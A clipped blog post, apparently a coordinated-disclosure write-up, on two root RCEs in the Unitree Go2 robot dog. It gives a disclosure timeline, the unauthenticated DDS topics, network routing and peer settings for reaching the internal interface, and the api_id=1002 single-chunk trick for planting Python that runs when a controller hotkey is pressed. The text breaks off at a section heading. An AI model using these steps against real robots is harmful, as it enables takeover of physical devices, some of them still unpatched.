---
title: "From DDS Packets to Robot Shells: Two RCEs in Unitree Go2 Robot Dog"
source: https://boschko.ca/unitree-go2-rce/
source_host: boschko.ca
clip_date: 2026-12-31T10:30:15+08:00
trace_id: 4c0320cb-5cff-422f-8a6b-67b64c4b26d8
content_hash: a19c4b2a0b4d319f056d2ad784c5c5a704555207d3d044886b2cfb4e6488f021
status: synced
tags:
  - 漏洞分析
  - Android逆向
series: null
feed_source: Boschko·IoT/机器人漏洞
ai_summary: TL;DR：DDS 主题未做身份认证，安卓本地数据库又可被篡改；两者结合，就能让宇树 Go2 在按下遥控器按键时以 root 执行任意 Python，并持久化。这一点已在两版固件上验证。
ai_summary_style: key-points
images_status:
  total: 55
  succeeded: 0
  failed_urls:
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-16.33.54@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/02/image-2.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/02/image-1.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.51.34@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-11.52.51@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-11.19.15@2x-1.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-12.00.43@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.00.54@2x-1.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.22.29@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.32.06@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.33.44@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.35.13@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.48.48@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.58.43@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.10.36@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.04.14@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.18.24@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-14.26.34@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/hotkey_list.txt.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.21.47@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-08.15.03@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/sent-revshell-payload--id-1761748169627-.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.49.00@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.32.36@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-12.16.56@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.42.35@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-20.03.03@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.53.26@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-11.53.44@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-08.27.38@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-19.21.28@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.30.18@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-04-at-22.41.25@2x-1.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/01/image-2.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-23.44.51@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-09.29.01@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.01.55@2x-1.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251030-234611.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251030-233527.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.48.08@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-12.03.32@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-16.24.03@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-11.59.56@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-12.01.22@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.24.48@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-30-at-23.43.46@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-15.54.33@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.45.26@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.46.49@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-09.50.14@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/Screenshot_20251031-095211.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.39.56@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-10.06.04@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-13.41.37@2x.png
    - https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-31-at-13.41.51@2x.png
notion_page_id: 44775244-d011-81ed-a6d5-f5701386e993
ioc:
  cves:
    - CVE-2026-27509
    - CVE-2026-27510
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> TL;DR：DDS 主题未做身份认证，安卓本地数据库又可被篡改；两者结合，就能让宇树 Go2 在按下遥控器按键时以 root 执行任意 Python，并持久化。这一点已在两版固件上验证。
> 
> - **CVE-2026-27509（DDS 未认证 RCE）：** 固件 V1.1.7 共暴露 67 个 DDS 主题。`actuator_manager.py` 订阅 `rt/api/programming_actuator/request`，却不校验发布者身份；只要发送 `api_id=1002`，就能把任意 Python 代码写入 `/unitree/etc/programming/` 并绑定到 R1+Y。
> - **分块上传缺陷：** 该逻辑只处理 `chunk_index==1`，因此用一个数据包（index=1、total_chunk_num=1）即可投递完整 payload；`program_uuid` 还另有一个路径穿越。
> - **V1.1.11 缓解：** `EnableTopicDiscoveryEndpoints=false` 使可枚举主题从 67 个降到 4 个，但只有 EDU 版本仍可被旧方法利用。
> - **CVE-2026-27510（App 本地数据库篡改）：** 修改 `unitree_go2.db` 中 `dog_programme.programme_text` 的 `pyCode` 字段植入代码，再推回手机，修正属主、权限（u0_a215）并做 restorecon，绑定按键后仍走同一执行代码。
> - **其它：** 依赖 CycloneDDS 0.10.2 与 unitree_sdk2_python；还需添加 `route add -net 192.168.123.0/24 192.168.1.7` 这条路由，解决内网不可达的问题。社区市场脚本存在供应链层面的风险；V1.1.13 已修复。

This is a lengthy technical write-up of CVE-2026-27509 and CVE-2026-27510, found alongside [@Ruikai,](https://x.com/ruikai?ref=boschko.ca) founder of [Pwn0](https://pwno.io/?ref=boschko.ca). We both threw in cash for the robot, and I invaded his living space for seven days of chipotle-fueled hacking. Regardless of who found what, we’ll be reporting everything together. Keep an eye on his [blog](https://retr0.blog/?ref=boschko.ca) for deep technical write-ups on the other vulnerabilities we found.

The blog is split into two parts that build on each other. Part one covers CVE-2026-27509, the unauthenticated RCE as root on V1.1.7, achieved by abusing the `rt/api/programming_actuator/*` DDS DataWriter to execute arbitrary Python. Part two, CVE-2026-27510, takes what we learned and introduces a new exploit primitive targeting the same `actuator_manager` in V1.1.11, this time by tampering with the [Blockly](https://developers.google.com/blockly?ref=boschko.ca) preprogrammed action blocks stored in the Android app's local database.

Both PoCs are triggered by pressing a keybinding on the physical controller. That was a **big** goal of ours and made buying the $400 controller feel worth it 😭. More importantly, the controller trigger makes the RCE persistent.

* * *

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/CleanShot-2025-11-03-at-16.33.54@2x.png)

Image source: https://www.techeblog.com/unitree-robot-2026-chinese-new-year-spring-festival-gala/

[Unitree](https://www.unitree.com/?ref=boschko.ca) (*Hangzhou Yushu Technology Co., Ltd*. 杭州宇树科技有限公司) is a Chinese developer of advanced consumer and commercial robots, founded in 2016 and based in Hangzhou, China. The company is known for its high‑performance quadrupedal robots (robot dogs) and, more recently, for affordable humanoids such as the [R1](https://www.unitree.com/R1?ref=boschko.ca) and the [*Rizz* Robot (G1)](https://www.unitree.com/g1?ref=boschko.ca).

Unitree was recently in the spotlight for their humanoid robots performing an advanced martial arts routine at China's 2026 Lunar New Year Gala.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/02/image-2.png)

Image source: https://www.techeblog.com/unitree-robot-2026-chinese-new-year-spring-festival-gala/

Unitree has been publicly advancing plans toward an IPO on Shanghai's STAR Market, targeting a valuation of around ¥50 billion (~$7 billion). As of a few weeks ago, Unitree humanoid robots were made available for direct purchase through Amazon.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2026/02/image-1.png)

Image source: https://fast-dds.docs.eprosima.com/en/2.6.x/fastdds/getting_started/definitions.html

* * *

### Disclosure Timeline

> Unitree is clearly working to rebuild trust with the security community after the [Unipwn](https://github.com/Bin4ry/UniPwn?ref=boschko.ca) incident. They have since gone live with their [Security Response Center](https://security.unitree.com/?ref=boschko.ca). Despite being stretched extremely thin (they need more dedicated security headcount IMHO), their teams always responded promptly and respected our work as security researchers. Notably, "Ixonz" from their security team deserves a special shoutout for going above and beyond, being responsive, & professional throughout disclosure.

-   October 24, 2025 — Received the Unitree G02 robot.
-   October 26, 2025 — Discovered the DDS vulnerability on firmware V1.1.7 🎉
-   October 27, 2025 — Drafted the initial technical blog detailing the PoC and findings.
-   October 29, 2025 — Contacted Unitree at security@unitree.com to ask for the proper channels for responsible disclosure.
-   October 30, 2025 — Unitree security responded, we shared technical details and a demo video, and they asked us to validate the PoC on V1.1.11.
-   October 30, 2025 — The original V1.1.7 PoC no longer worked on V1.1.11 due to suppressed DDS topics.
-   October 30, 2025 — Discovered the local database modification RCE leveraging the same underlying vulnerable code that achieved RCE on V1.1.11 🎉
-   November 03, 2025 — Submitted evidence for the V1.1.11 RCE to Unitree, including a demo video and POC code to assist with validating V1.1.7.
-   November 07, 2025 — Unitree replied, validating the DDS exposure & accessibility of DDS topics on v1.1.7 and v1.1.11 (*EDU version*).
-   November 06, 2025 — The technical report was shared outside of Unitree, without our consent, and was unknowingly **shared** on X by a researcher at a Chinese security lab ☹️.
-   November 07, 2025 — We informed Unitree that the unindexable, unsitemapped, tagged, tracked, custom URL provided exclusively to them had somehow been redistributed without our knowledge. It was taken down, and communication moved from Email to Telegram.
-   November 07, 2025 — The researcher on X was contacted & the tweet removed. (We believe this was an honest mistake. Regardless, they should not have had access to the link.)
-   November 10, 2025 — The Unitree security team validated & reproduced the DDS exploit on versions V1.1.7-V1.1.11 EDU.
-   November 18, 2025 — The Unitree security team validated & reproduced the mobile DB modification that led to RCE, affecting at minimum version V1.1.7-V1.1.11.
-   November 19, 2025 — Unitree launched their official responsible disclosure program [https://security.unitree.com](https://security.unitree.com/?ref=boschko.ca).
-   December 30, 2025 — Follow-up and 60-day disclosure notice. Unitree's security team mentioned they had pushed a fix for CVE-2026-27510. We did **not** retest. A Fix for CVE-2026-27510 was mentioned to be in progress.
-   January 5, 2026 — Attempted to reserve CVE through a CNA.
-   February 20, 2026 — Reached out to [VulnCheck](https://www.vulncheck.com/?ref=boschko.ca) to obtain CVEs & two were reserved within hours. Unitree was notified the same day, along with the date of intended publication.
-   February 24, 2026 — Unitree pushed OTA patches in V1.1.13 to address CVE-2026-27510 & they've implemented strict review criteria's to vet uploaded *marketplace* scripts.
-   February 27, 2026 — Publishing blog 🎉

* * *

### Affected Versions

The following firmware versions of the Unitree Go2 (AIR) are confirmed vulnerable:

-   CVE-2026-27509: V1.1.7, V1.1.8, V1.1.9, V1.1.11 (EDU)
-   CVE-2026-27510: V1.1.7, V1.1.8, V1.1.9, V1.1.11

Versions 1.0.24, 1.0.25, 1.1.1, 1.1.2, 1.1.3, and 1.1.4 may also be affected, as well as other Unitree products not listed here. This is not an exhaustive list & we did not have access to every firmware version or hardware model.

Per our communications with Unitree's security team, patches have been pushed as part of V1.1.13. CVE-2026-27509 will likely not be addressed in EDU versions due to the nature and requirements of that offering, though this is subject to change. Unitree may also release their own advisory.

* * *

## Initial Recon

We didn't start from scratch. [RoboVerse](https://wiki.theroboverse.com/?ref=boschko.ca) is an active community focused on developing and reversing Unitree robots. We used their V1.1.7 jailbreak and [legion1581’s recovery script](https://github.com/legion1581/go2_firmware_tools/tree/1.1.x?ref=boschko.ca) to flash the firmware onto our Go2. This version lets us gain SSH access using the [UniPwn](https://github.com/Bin4ry/UniPwn?ref=boschko.ca) exploits, giving us a root shell so we can begin analyzing and reversing our Go2.

This was necessary because the UART RX pin is disabled in U-Boot, preventing access to the CLI. This was easiest for us, we had just received the robot & weren’t feeling too frisky about unsoldering components or messing with the MCU.

> This created uncertainty when reporting to the Unitree security team, as we couldn't definitively distinguish between vulnerabilities present in stock firmware versus those potentially introduced by patched/jailbroken binaries.

Upon getting a shell, we quickly discovered that certain memory-intensive processes were Python.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-10.51.34@2x.png)

Image source: https://fast-dds.docs.eprosima.com/en/2.6.x/fastdds/getting_started/definitions.html

`programming_actuator` stood out & the name suggests functionality for uploading and executing code. Actuators take actions, so it wasn’t unreasonable to assume that `programming_actuator.py` might accept user programs and execute them to control the robot’s behavior.

Looking at the first few lines of `actuator_manager.py` we see a lot of imports for `cyclonedds`. That seems like a good place to start.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-11.52.51@2x.png)

Image source: https://fast-dds.docs.eprosima.com/en/2.6.x/fastdds/getting_started/definitions.html

* * *

## What is a DDS?

Unitree Go2 uses [**Eclipse CycloneDDS**](https://github.com/eclipse-cyclonedds/cyclonedds?ref=boschko.ca) (version 0.10.2) and its middleware for inter-process communication. DDS (Data Distribution Service) is a communication method that operates on a publish-subscribe model. It's a lot like [MQTT](https://mqtt.org/?ref=boschko.ca). DDS actually took a fair amount of time to understand/grasp. If you need to fall asleep, " [A Security Analysis of the Data Distribution Service (DDS) Protocol](https://documents.trendmicro.com/assets/white_papers/wp-a-security-analysis-of-the-data-distribution-service-dds-protocol.pdf?ref=boschko.ca) " is a good read & helped us understand its use case.

DDS is basically a smart message bus. Instead of components calling each other directly via an API, they publish messages to **topics**, and interested components subscribe to those topics.

![](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/11/image.png)

Image source: https://fast-dds.docs.eprosima.com/en/2.6.x/fastdds/getting_started/definitions.html

Imagine DDS as a **radio broadcast** where publishers are radio stations transmitting on specific frequencies (topics), and subscribers are radios tuned to those frequencies. Nobody needs to know who's listening or who's broadcasting, they just need to agree on the frequency. Every application joins a **Domain,** which is like a VLAN for DDS. **Topics** are named typed messaging channels. Below are a few examples from the Go2.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-11.19.15@2x-1.png)

cyclonedds ps -t "rt/programming_actuator/"

When a participant joins a DDS domain, it discovers other participants via multicast. Publishers (responsible for publishing data by creating different DataWriters to publish specific types of data to different Topics) and Subscribers (responsible for subscribing to and receiving data by creating different DataReaders to subscribe to different data types) write/read messages to Topics. However, the publisher doesn't know who's subscribed, and subscribers don't know who's publishing. They just agree on the topic name and data type and a strict QOS policy defines the message delivery guarantees.

Using the `cyclonedds ps -t "rt/programming_actuator/"` on the robot, we can inspect the DDS participants and topics related to the programming actuator service. This command displays the participant information, Quality of Service (QoS) settings, topic details, and publication information for any topics matching the specified filter.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-12.00.43@2x.png)

cyclonedds ps -t "rt/programming_actuator/"

The domain participant ID is `011061b6-af41-e839-23d1-e36a000001c1` and it has a few properties defined for it. The participant's QoS liveliness lease duration is 10 seconds. The topic is `rt/programming_actuator/response` and this participant has a Publisher (DataWriter) on the topic with the writer GUID of `011061b6-af41-e839-23d1-e36a00000203`. Currently, there are no subscribers shown for this topic in this output.

DDS has no built-in authentication in the default configuration. The DDS Security specification (DDS-Sec) exists, but it's not implemented on the Unitree Go2. Therefore, any device on the network can join `domain 0` and participate in DDS communication without credentials. The actual message structure for this would resemble the following.

```go
Request_ {
    RequestHeader_ header {
        RequestIdentity_ identity {
            int64 id;        // Unique request identifier
            int32 api_id;    // Operation ID (1002 = send_program)
        }
        RequestLease_ lease {
            int32 id;        // Lease identifier (unused)
        }
        RequestPolicy_ policy {
            int32 priority;  // Message priority
            bool noreply;    // Whether response is expected
        }
    }
    string parameter;        // JSON-encoded payload
    sequence<uint8> binary;  // Binary data (unused)
}
```

DDS uses RTPS (Real-Time Publish-Subscribe), which operates primarily over UDP multicast. During discovery, we send out RTPS discovery packets over UDP multicast to announce our participant, and then listen for other participants' announcements (via UDP multicast on the discovery endpoints). These discovery messages advertise available topics, DataWriters, and DataReaders. Once discovery completes, the actual data exchange happens via unicast between matched endpoints. We were able to retrieve the topic data on version V1.1.7. These are all the topics we can subscribe to.

On V1.1.7 firmware, the following topics would be available for subscription.

```bash
[*] Joining DDS domain 0...
[*] Discovering topics from robot at 192.168.123.161...

1761841554.188194 [0]    6956286: config: //CycloneDDS/Domain/General: 'NetworkInterfaceAddress': deprecated element (CYCLONEDDS_URI+0 line 4)

[+] Found 67 active topics:
    → rt/api/assistant_recorder/request
    → rt/api/assistant_recorder/response
    → rt/api/audiohub/request
    → rt/api/audiohub/response
    → rt/api/bashrunner/request
    → rt/api/bashrunner/response
    → rt/api/config/request
    → rt/api/config/response
    → rt/api/fourg_agent/request
    → rt/api/fourg_agent/response
    → rt/api/gas_sensor/request
    → rt/api/gesture/request
    → rt/api/gpt/request
    → rt/api/gpt/response
    → rt/api/motion_switcher/request
    → rt/api/motion_switcher/response
    → rt/api/obstacles_avoid/request
    → rt/api/obstacles_avoid/response
    → rt/api/pet/request
    → rt/api/pet/response
    → rt/api/programming_actuator/request
    → rt/api/programming_actuator/response
    → rt/api/robot_state/request
    → rt/api/robot_state/response
    → rt/api/sport/request
    → rt/api/sport/response
    → rt/api/sport_lease/response
    → rt/api/uwbswitch/request
    → rt/api/uwbswitch/response
    → rt/api/videohub/request
    → rt/api/videohub/response
    → rt/api/vui/request
    → rt/api/vui/response
    → rt/arm_Command
    → rt/audiohub/player/state
    → rt/config_change_status
    → rt/frontvideostream
    → rt/gesture/result
    → rt/gnss
    → rt/gpt_cmd
    → rt/gptflowfeedback
    → rt/lf/lowstate
    → rt/lf/sportmodestate
    → rt/lowcmd
    → rt/lowstate
    → rt/multiplestate
    → rt/pet/flowfeedback
    → rt/programming_actuator/command 
    → rt/public_network_status
    → rt/qt_add_edge
    → rt/qt_add_node
    → rt/qt_command
    → rt/rtc/state
    → rt/rtc_status
    → rt/selftest
    → rt/servicestate
    → rt/servicestateactivate
    → rt/sportmodestate
    → rt/uslam/client_command
    → rt/uslam/cloud_map
    → rt/uslam/server_log
    → rt/utlidar/cloud
    → rt/utlidar/cloud_base
    → rt/utlidar/cloud_deskewed
    → rt/utlidar/grid_map
    → rt/utlidar/height_map
    → rt/utlidar/height_map_array
```

We'll come back to this during PoC phase.

* * *

## Application Routing

You can find nice high-level architecture overviews of the Go2 [here](https://wiki.theroboverse.com/en/about?ref=boschko.ca). The Unitree Go2 has two main network interfaces (different physical/virtual nets) with distinct IPs.

-   eth0 (Ethernet) at `192.168.123.161` is the robot's internal services network
-   wlan0 (WiFi) at `192.168.1.7` is the robot's external network (this may change depending on your network)

In our setup, the robot obtains an external-facing IP on the same LAN as the attacker (`192.168.1.7`), while `192.168.123.161` remains the robot’s internal interface where `actuator_manager` listens.

DDS discovery uses multicast for the initial “ *hello, I’m here* ” phase. That multicast announcement is visible across interfaces, so when our attacker joins DDS `domain **0**`, the robot’s network stack forwards the multicast to the internal interface and `actuator_manager` replies “ *Hey, I’m subscribed to `programming_actuator`!*”

However, after discovery, DDS switches to unicast UDP for actual data transfer. The attacker (`192.168.1.2`) then tries to send payloads directly to `192.168.123.161`, but there is no route from the attacker into the robot’s internal `192.168.123.0/24` network. The robot’s internal network is isolated and not routable from the attacker’s interface by default, so the exploit traffic never reaches `actuator_manager`. If the Go2 is connected to the router or to the attacker's machine, adding a route is the simplest fix `sudo route add -net 192.168.123.0/24 192.168.1.7`. This tells the attacker’s host how to reach `192.168.123.0/24` via the robot’s external IP and lets the unicast DDS data reach `192.168.123.161`.

If adding a route is not possible or desirable, CycloneDDS supports explicit peer configuration. In the CVE-2026-27509 PoC we instruct the DDS client to connect directly to the internal address (`192.168.123.161`), bypassing normal routing and any multicast/unicast mismatch:

```html
os.environ['CYCLONEDDS_URI'] = '''<CycloneDDS>
  <Domain id="0">
    <General>
      <NetworkInterfaceAddress>en5</NetworkInterfaceAddress>
    </General>
    <Discovery>
      <Peers>
        <Peer address="192.168.123.161"/>
      </Peers>
    </Discovery>
  </Domain>
</CycloneDDS>'''
```

This is purely a client-side configuration. The robot's DDS service accepts connections from any peer (because authentication is disabled), so once our DDS client finds the right network path, the connection gets established. CycloneDDS handles the low-level network plumbing so the client can communicate directly with the internal service address.

* * *

## The Vulnerability in actuator_manager.py

I won't be re-uploading Unitree's code. You can grab it yourself from the latest jailbroken rootfs in this [Yandex Drive](https://disk.yandex.com/d/9cjTdkCc_MvnRw?ref=boschko.ca). `actuator_manager.py` serves as an orchestrator for tasking and mapping saved script's containing sequential robot actions. This script is assigned to one of three controller button combinations. Upon activation, it dispatches a pre-programmed action sequence for the Go2 robot to perform.

### 1\. Unauthenticated DDS Topic Access

The critical security assumption is that all participants on the DDS network are trusted. Therefore, there's no authentication mechanism to verify who's joining the network or publishing DDS messages.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.00.54@2x-1.png)

actuator_manager.py

This creates a DDS topic for receiving programming requests and a DataReader (subscriber) that listens for messages. The DDS subscriber is listening to the topic `rt/api/programming_actuator/request`. Any device that can join DDS `domain 0` can publish messages to this topic, and the robot will blindly accept and process them. The only caveat when building our exploit is that the DDS QoS settings **must match** what the robot expects. If they don't, messages are silently dropped.

### 2\. Missing Authorization Check

Once you can send DDS "messages" to the robot, the next question is " *What can you tell it to do?*". The `actuator_manager.py` service provides a few functions in the way of an `api_id` found in the message header (it's not really an API, I'll just call it an API from now on). It's more of a pseudo-function selector.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.22.29@2x.png)

actuator_manager.py

The code routes messages to handlers based solely on the `api_id` value, without ever checking if the sender has permission to invoke that function. The code essentially says " *You specified `api_id=1002`? Okay, let me upload your code!*"

### 3\. Code Injection

Authentication and authorization issues aside, this upload 'API' should at least validate the code it's accepting. Instead, `actuator_manager.py` accepts arbitrary Python code as a string and writes it straight to disk without any validation.

When the robot receives a message with `api_id=1002`, it routes to the code upload handler & the robot will parse the JSON payload.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.32.06@2x.png)

actuator_manager.py

This is what allows us to define a controller shortcut that triggers an actuator.

```toml
chunk_content = ''  # <-- hold the malicious code
program_uuid = ''   # <-- become the filename
bind_hotkey = ''    # <-- what controller button to bind to
```

Ironically, the robot performs exactly one validation check, confirming that a field parameter exists. The actual content of that parameter is never examined. It will also later perform a hotkey validation because the only hotkeys allowed are `R1+Y`, `L2+Y,` `L1+Y`, whose states are set in `/unitree/etc/programming/hotkey_list.txt`

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.33.44@2x.png)

actuator_manager.py

The robot then validates the **structure** (not the content).

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.35.13@2x.png)

actuator_manager.py

This part is *really* interesting. Unitree designed this API to support large programs split across multiple chunks (like uploading a 50KB program in 5x 10KB pieces). But the implementation is broken. This is super convenient for us.

![⚠️ 图片托管失败](https://storage.ghost.io/c/29/6a/296af8dc-aee9-49ab-b451-8f11e2049940/content/images/2025/10/CleanShot-2025-10-29-at-13.48.48@2x.png)

actuator_manager.py

Only `chunk_index == 1` is ever processed. If we send `chunk_index=0`, `chunk_index=2`, `chunk_index=3` they're all getting ignored. It's only checking if chunk 1 is stored. So, from a payload/exploit perspective, we can send everything in a single chunk by setting `chunk_index=1` and `total_chunk_num=1` which is very simple and reliable.

Once sent, the robot stores our malicious code in memory via `hotkey_manager.add_program_cache(chunk_content)` (line 276), but it's not on disk yet.

Looking at line 279, we see that when all chunks are received (in our case, just chunk 1), the code checks `if chunk_index == total_chunk_num:` and triggers `hotkey_manager.update_hotkey_list(bind_hotkey, program_uuid)`. This transitions us to looking at `hotkey_manager.py`.

### 4\. Arbitrary File Write as Root

